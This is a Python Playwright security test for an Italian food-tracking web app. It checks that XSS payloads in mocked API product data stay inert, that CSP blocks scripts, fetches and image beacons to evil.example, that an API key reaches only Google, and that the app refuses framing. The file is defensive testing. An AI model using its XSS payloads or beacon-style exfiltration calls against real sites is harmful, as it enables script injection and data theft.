"""Browser security checks: CSP, framing, XSS through API data, key never leaves for other hosts.
Run: python3 security_check.py   (needs Playwright with Chromium)"""
import functools, http.server, json, socketserver, threading, os
from playwright.sync_api import sync_playwright

APP = os.path.dirname(os.path.abspath(__file__))
class Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass

httpd = socketserver.TCPServer(('127.0.0.1', 0), functools.partial(Quiet, directory=APP))
port = httpd.server_address[1]
threading.Thread(target=httpd.serve_forever, daemon=True).start()
BASE = f'http://127.0.0.1:{port}/'
XSS = '<img src=x onerror="window.__pwned=1">Pesto'
results = {}

with sync_playwright() as p:
    b = p.chromium.launch()
    ctx = b.new_context()
    page = ctx.new_page()
    hosts = []
    page.on('request', lambda r: hosts.append(r.url.split('/')[2]))
    page.route('https://world.openfoodfacts.org/**', lambda r: r.fulfill(json={"status": 1, "product": {
        "code": "8000000000001", "product_name": XSS, "brands": '<b onmouseover="window.__pwned=2">Brand</b>',
        "nutriments": {"energy-kcal_100g": 500, "proteins_100g": 5, "carbohydrates_100g": 6, "fat_100g": 50}}},
        headers={"Access-Control-Allow-Origin": "*"}))
    page.route('https://generativelanguage.googleapis.com/**', lambda r: r.fulfill(json={"models": []}, headers={"Access-Control-Allow-Origin": "*"}))
    page.route('https://evil.example/**', lambda r: r.fulfill(body='ok'))
    page.goto(BASE + '#aggiungi')
    page.wait_for_selector('.tools')

    # 1. XSS through product data from an API
    page.click('.tool:has-text("Barcode")')
    page.fill('input[aria-label="Codice a barre"]', '8000000000001')
    page.click('.sheet button:has-text("Cerca")')
    page.wait_for_selector('.item h3')
    results['xss_rendered_as_text'] = page.inner_text('.item h3') == XSS
    results['xss_executed'] = page.evaluate('window.__pwned || 0') != 0
    results['xss_no_img_element'] = page.evaluate("document.querySelectorAll('.item img').length") == 0

    # 2. CSP: injected scripts and connections to other hosts
    results['csp_blocks_inline_script'] = page.evaluate("(()=>{const s=document.createElement('script');s.textContent='window.__inl=1';document.body.append(s);return !window.__inl})()")
    results['csp_blocks_other_host'] = page.evaluate("fetch('https://evil.example/x').then(()=>false).catch(()=>true)")
    results['csp_blocks_external_script'] = page.evaluate("new Promise(r=>{const s=document.createElement('script');s.src='https://evil.example/x.js';s.onerror=()=>r(true);s.onload=()=>r(false);document.body.append(s)})")
    results['csp_blocks_image_beacon'] = page.evaluate("new Promise(r=>{const i=new Image();i.onerror=()=>r(true);i.onload=()=>r(false);i.src='https://evil.example/p.png?d=1'})")

    # 3. Key: stored locally, sent only as a header to Google, never in URLs or exports
    page.goto(BASE + '#impostazioni')
    page.fill('input[type=password]', 'AIzaSECRET-TEST-KEY-1234567890')
    page.click('text=Salva e verifica')
    page.wait_for_timeout(800)
    reqs = []
    page.on('request', lambda r: reqs.append((r.url, r.headers)))
    page.goto(BASE + '#impostazioni')
    page.click('text=Salva e verifica')
    page.wait_for_timeout(800)
    results['key_never_in_url'] = all('SECRET' not in u for u, _ in reqs)
    results['key_only_sent_to_google'] = all('generativelanguage.googleapis.com' in u for u, h in reqs if any('SECRET' in str(v) for v in h.values()))
    with page.expect_download() as dl:
        page.click('text=Esporta JSON')
    exported = open(dl.value.path()).read()
    results['key_not_in_export'] = 'SECRET' not in exported
    results['hosts_besides_test_target'] = sorted(set(h for h in hosts + [u.split('/')[2] for u, _ in reqs] if h != 'evil.example'))

    # 4. Framing by another site
    frame_page = ctx.new_page()
    frame_page.route('https://attacker.example/', lambda r: r.fulfill(content_type='text/html', body=f'<iframe id=f src="{BASE}" width=400 height=400></iframe>'))
    frame_page.goto('https://attacker.example/')
    frame_page.wait_for_timeout(1500)
    fr = frame_page.frames[1]
    results['refuses_to_run_in_frame'] = 'non funziona dentro altre pagine' in fr.inner_text('body')
    b.close()

print(json.dumps(results, indent=1))
bad = [k for k, v in results.items() if (k == 'xss_executed' and v) or (k != 'xss_executed' and v is False)]
print('FAILED:', bad if bad else 'none')
